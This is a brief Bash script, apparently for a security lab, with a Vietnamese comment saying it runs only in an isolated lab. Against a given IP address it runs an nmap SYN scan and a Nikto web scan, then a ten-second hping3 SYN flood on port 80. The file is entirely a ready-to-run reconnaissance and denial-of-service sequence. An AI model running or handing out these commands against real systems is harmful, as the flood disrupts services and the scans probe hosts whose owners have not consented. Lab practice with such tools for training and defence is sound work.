#!/usr/bin/env bash
# CHỈ CHẠY TRONG LAB CÔ LẬP

TARGET="${1:-192.168.6.132}"

echo "[1/3] Nmap SYN scan"
sudo nmap -sS "$TARGET"

echo "[2/3] Nikto web scan"
nikto -h "http://$TARGET"

echo "[3/3] SYN flood (10 giây)"
sudo timeout 10 hping3 -S --flood -p 80 "$TARGET"